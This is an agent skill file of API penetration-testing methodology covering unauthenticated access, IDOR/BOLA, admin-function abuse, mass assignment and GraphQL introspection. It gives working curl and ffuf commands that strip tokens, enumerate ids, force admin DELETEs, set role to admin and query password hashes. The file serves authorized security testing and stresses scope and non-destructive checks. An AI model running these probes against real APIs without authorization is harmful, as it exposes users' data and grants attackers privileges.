---
name: api-noauth-hunt
description: 'Hunts unauthenticated and broken-authorization API access on REST and GraphQL
  backends — endpoints that return real data, or accept writes/deletes, with no token, an
  expired/blank token, or another user''s object id. Covers missing-authentication (CWE-306)
  endpoints that respond 200 with live records, Broken Object Level Authorization / IDOR
  (API1:2023-BOLA) by swapping ids/UUIDs/emails, Broken Function Level Authorization
  (API5:2023) reaching admin/CRUD verbs, Broken Authentication (API2:2023) via stripped
  Authorization headers, mass-assignment and CRUD abuse (POST/PUT/PATCH/DELETE), GraphQL
  introspection and field-level auth gaps, hidden/undocumented and versioned endpoints
  (/api/v1 vs /v2, swagger/openapi descriptors), and the discipline to tell a real
  unauthenticated data return from a 200 empty body or a login/redirect page. Use when testing
  a REST/GraphQL API for no-auth data exposure, IDOR/BOLA, admin-function access, or CRUD
  abuse, or enumerating undocumented endpoints. Activates for /api/, /v1//v2, Bearer-less
  requests, IDOR, BOLA, GraphQL introspection, swagger.json, ffuf, and Authorization-header
  removal.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- API-security
- no-auth
- BOLA
- IDOR
- broken-authentication
- broken-function-level-authorization
- mass-assignment
- graphql
- rest
- crud
- recon
- bug-bounty
- ATT&CK-T1190
- OWASP-API1
- OWASP-API2
- CWE-306
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1213
- T1530
owasp:
- API1:2023-Broken-Object-Level-Authorization
- API2:2023-Broken-Authentication
- API5:2023-Broken-Function-Level-Authorization
related_skills:
- source-leak-hunt
- hunt-open-redirect
- hunt-rce
---
# Unauthenticated & Broken-Authorization API Hunting

## When to Use

Use this skill when the target exposes a REST or GraphQL API and you want to find endpoints that
return real data — or accept writes and deletes — with **no authentication**, an **expired or
blank token**, or **another user's object id**. These are the most common and highest-impact API
bugs: the top three OWASP API risks (BOLA, Broken Authentication, Broken Function Level
Authorization) are all authorization failures, and they leak or mutate data with a single
crafted request.

Every `/api/*` route, mobile-app backend, GraphQL endpoint, and admin/CRUD verb is a candidate.
Priority work:

- **Missing authentication (CWE-306)** — an endpoint that returns live records with no token.
- **BOLA / IDOR (API1:2023)** — swapping an object id/UUID/email returns another user's data.
- **Broken Function Level Authorization (API5:2023)** — a low-priv user reaching admin verbs
  (`DELETE /api/users/{id}`, `POST /api/admin/*`).
- **Mass assignment / CRUD abuse** — setting `role`/`is_admin`/`price` fields the UI hides.
- **GraphQL** — introspection enabled and field-level auth gaps exposing sensitive types.

**Authorization:** only test APIs covered by an explicit, written engagement scope. Use your own
test accounts for IDOR (e.g. account A's token against account B's ids you created), never read
or modify real third-party records, and prefer read/GET probes over destructive verbs — confirm
write/delete access with a benign field or a record you own, not by deleting live data.

## Prerequisites

- `curl` / Burp Suite (or `mitmproxy`) for request crafting and replay.
- `ffuf` + SecLists (API wordlists) for endpoint and parameter discovery.
- API descriptors when available: `swagger.json`, `openapi.json`, GraphQL introspection,
  or a mobile app's decompiled strings.
- At least two test accounts (A and B) for BOLA/IDOR, plus an unauthenticated baseline.

## Verification Gate (read first — non-negotiable)

A 200 status is **not** proof of unauthenticated access. APIs return 200 with empty arrays,
login pages, redirects, or generic "ok" envelopes for unauthorized requests. The grounding
discipline: claim no-auth/BOLA access only when the response carries **real, sensitive,
caller-specific data** that the request was not entitled to.

**NOT confirmation:**
- 200 with `[]`, `{}`, `{"data":null}`, or `{"items":[]}` — the auth layer returned an empty
  set, you accessed nothing.
- 200 whose body is an HTML **login page** or a JS app shell — the API gateway served the SPA,
  not data.
- A 302 to `/login`, or a 200 that is identical for a valid and an invalid id — generic handler.
- A public/marketing endpoint that is *meant* to be unauthenticated (status pages, public
  catalogs) — not a finding.

**IS confirmation:**
- Real records with sensitive fields (emails, PII, internal ids, tokens) returned with **no**
  `Authorization` header.
- **BOLA:** account A's token (or no token) returns account B's distinct private data — diff the
  bodies for B's known values to prove cross-tenant access, not just a 200.
- **BFLA:** an admin-only verb succeeds for a low-priv/no-priv caller and the **side effect is
  observable** (the record actually changed / was created).
- **Write/CRUD:** a follow-up GET shows the object was created, modified, or deleted.

**Workflow:** establish the authed baseline first (what a legitimate request returns), then strip
the token / swap the id → compare bodies field-by-field → claim the bug only when unauthorized
data or a confirmed side effect appears. An empty 200 is retracted.

## Workflow

### Step 1 — Discover endpoints and descriptors
```bash
# API descriptors hand you the whole surface
for d in swagger.json openapi.json api-docs v2/api-docs swagger/v1/swagger.json \
  graphql .well-known/openapi.json; do
  curl -sk -o /dev/null -w "%{http_code} $d\n" "https://$TARGET/$d"
done
# Brute paths + versions
ffuf -u "https://$TARGET/api/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -mc all -fc 404
ffuf -u "https://$TARGET/api/vFUZZ/users" -w <(seq 1 5) -mc 200   # version drift: v1 unauth, v2 fixed
```
Also mine JS bundles and mobile apps for `fetch('/api/...')`, base URLs, and hardcoded ids.

### Step 2 — Test missing authentication (strip the token)
```bash
# Baseline (authed), then the same request with NO Authorization header
curl -s "https://$TARGET/api/v1/users/me" -H "Authorization: Bearer $TOKEN" -o authed.json
curl -s "https://$TARGET/api/v1/users/me" -o noauth.json
diff <(jq -S . authed.json) <(jq -S . noauth.json)   # real data in noauth.json = CWE-306
# Also try a blank/garbage/expired token — broken auth often accepts any string
curl -s "https://$TARGET/api/v1/orders" -H "Authorization: Bearer x" | jq '.[0]'
```

### Step 3 — BOLA / IDOR (swap the object id)
```bash
# Account A's token against account B's id (a record you own as B)
for id in $(seq 1000 1010); do
  echo -n "$id: "
  curl -s "https://$TARGET/api/v1/invoices/$id" -H "Authorization: Bearer $TOKEN_A" \
    | jq -r '.owner_email // .error // "empty"'
done
# UUID/email-keyed objects: substitute B's identifier directly
curl -s "https://$TARGET/api/v1/users/$UUID_B/profile" -H "Authorization: Bearer $TOKEN_A"
```
Confirm the returned record contains B's distinct values — a 200 alone is not BOLA.

### Step 4 — Broken Function Level Authorization (reach admin verbs)
```bash
# Try the admin path / method as a low-priv or no-priv caller
curl -s -X GET    "https://$TARGET/api/v1/admin/users" -H "Authorization: Bearer $LOW_TOKEN"
curl -s -X DELETE "https://$TARGET/api/v1/users/9999"  -H "Authorization: Bearer $LOW_TOKEN" -w "%{http_code}\n"
# Method override tricks when verbs are filtered at the proxy
curl -s -X POST "https://$TARGET/api/v1/users/9999" -H "X-HTTP-Method-Override: DELETE" -H "Authorization: Bearer $LOW_TOKEN"
```
Verify the side effect with a follow-up GET — don't trust the response code alone.

### Step 5 — Mass assignment / CRUD abuse
```bash
# Inject fields the UI never sends (privilege/price/owner)
curl -s -X PATCH "https://$TARGET/api/v1/users/me" -H "Authorization: Bearer $LOW_TOKEN" \
  -H "Content-Type: application/json" -d '{"role":"admin","is_admin":true}'
curl -s "https://$TARGET/api/v1/users/me" -H "Authorization: Bearer $LOW_TOKEN" | jq '.role'
```

### Step 6 — GraphQL
```bash
# Introspection (whole schema) — often left on
curl -s "https://$TARGET/graphql" -H "Content-Type: application/json" \
  -d '{"query":"{__schema{types{name fields{name}}}}"}' | jq '.data.__schema.types | length'
# Field-level auth gap: query a sensitive type with no/low token
curl -s "https://$TARGET/graphql" -H "Content-Type: application/json" \
  -d '{"query":"{users{id email passwordHash}}"}'
# Batched/aliased queries to bypass per-request rate limits or object checks
```

### Step 7 — Chain and quantify
Aggregate: how many records does the no-auth endpoint expose? Does IDOR span tenants? Does a
recovered admin token or mass-assigned `is_admin` unlock further APIs? Document the blast radius
with evidence before reporting.

## Payload / Technique Reference

| Weakness | Probe | Confirm |
|----------|-------|---------|
| Missing auth (CWE-306) | resend request with no `Authorization` header | real records returned |
| Broken auth (API2) | blank / garbage / expired Bearer token | data instead of 401 |
| BOLA / IDOR (API1) | swap numeric id / UUID / email to another user's | B's distinct data in body |
| BFLA (API5) | call admin verb/path as low/no-priv; `X-HTTP-Method-Override` | observable side effect |
| Mass assignment | add `role`/`is_admin`/`owner`/`price` to JSON body | field persists on GET |
| Version drift | `/api/v1/...` vs `/api/v2/...` | older version skips the new auth check |
| GraphQL introspection | `{__schema{types{name}}}` | full schema returned |
| GraphQL field auth | query sensitive field with low/no token | sensitive value returned |

Discovery helpers:
```bash
ffuf -u "https://$TARGET/api/v1/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/api/objects.txt -mc 200,401,403 -fc 404
# 401/403 (not 404) maps the real surface even when unauth fails — then attack those with tokens
```

## Validation Gate (before reporting)

Confirm all three — the grounding gate that separates a finding from a 200:

1. **What can the attacker do now?** Show **real, caller-unentitled data** (PII, another tenant's
   records, a token) or a **confirmed side effect** (object created/modified/deleted, verified by
   a follow-up GET). An empty array, a login page, or a bare 200 fails this gate.
2. **What does the victim lose?** Mass PII/data exposure, cross-tenant access, account takeover,
   or data destruction. Quantify scale (how many records, how many users) and name the data — a
   single non-sensitive record is Low.
3. **Reproducible in 10 minutes from scratch?** A Burp request (or one `curl`) with the exact
   header/id change reproduces it, the baseline-vs-attack diff is unambiguous, and a second
   person follows the steps to the same data.

## Key Concepts

| Term | Definition |
|------|-----------|
| **BOLA / IDOR** | Broken Object Level Authorization — swapping an id returns another user's object |
| **BFLA** | Broken Function Level Authorization — a low-priv caller reaching admin functions/verbs |
| **CWE-306** | Missing authentication — an endpoint serves data with no credential at all |
| **Mass assignment** | Binding client JSON to model fields the UI hides (`role`, `is_admin`) |
| **Introspection** | GraphQL query that returns the full schema — maps hidden types/fields |
| **Version drift** | An older API version (`/v1`) lacking the auth check added to `/v2` |

## Tools & Systems

- **Burp Suite / mitmproxy** — capture the authed baseline, then replay with the token/id changed
- **curl + jq** — scriptable no-auth and IDOR probes with field-level diffing
- **ffuf + SecLists** — endpoint, version, and object-id discovery (treat 401/403 as surface map)
- **GraphQL introspection / graphql-cop / clairvoyance** — schema recovery and field-auth checks
- **swagger/openapi descriptors** — the fastest route to the full endpoint surface

## Common Pitfalls

- **Calling a 200 "no-auth access."** The defining false positive — empty arrays, login pages,
  and SPA shells all return 200. Require real, unentitled data (see the Verification Gate).
- **Skipping the authed baseline.** Without knowing what a legitimate request returns you can't
  prove the unauthorized one leaked anything — always diff against the baseline.
- **Reporting public endpoints.** Status pages and public catalogs are *meant* to be open — not
  findings.
- **Trusting response codes for writes.** A 200/204 on a DELETE may be a stub — verify the side
  effect with a follow-up GET.
- **Destructive IDOR on real data.** Use records you own across your own test accounts; never
  delete or alter third-party data to "prove" the bug.

## Related Skills & Chains

- **source-leak-hunt** — leaked `.env`/swagger/sourcemaps expose API base URLs, keys, and hidden
  endpoints that seed this skill's discovery phase.
- **hunt-rce** — a mass-assigned `is_admin` or a no-auth admin API often reaches an exec/config
  endpoint (script console, deserialization sink) → RCE.
- **hunt-open-redirect** — OAuth/SSO callback and `redirect_uri` handling on API auth flows
  overlaps with broken-authentication testing.
- Pairs with Hannibal's recon dorks for `inurl:/api/`, `ext:json swagger`, and exposed
  `openapi.json` — dorks surface candidate APIs; this skill confirms and exploits the auth gaps.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures and the OWASP API Security Top 10 (2023); the source endpoint declined verbatim
reproduction, so this skill was authored from established, accurate API-authorization methodology.*
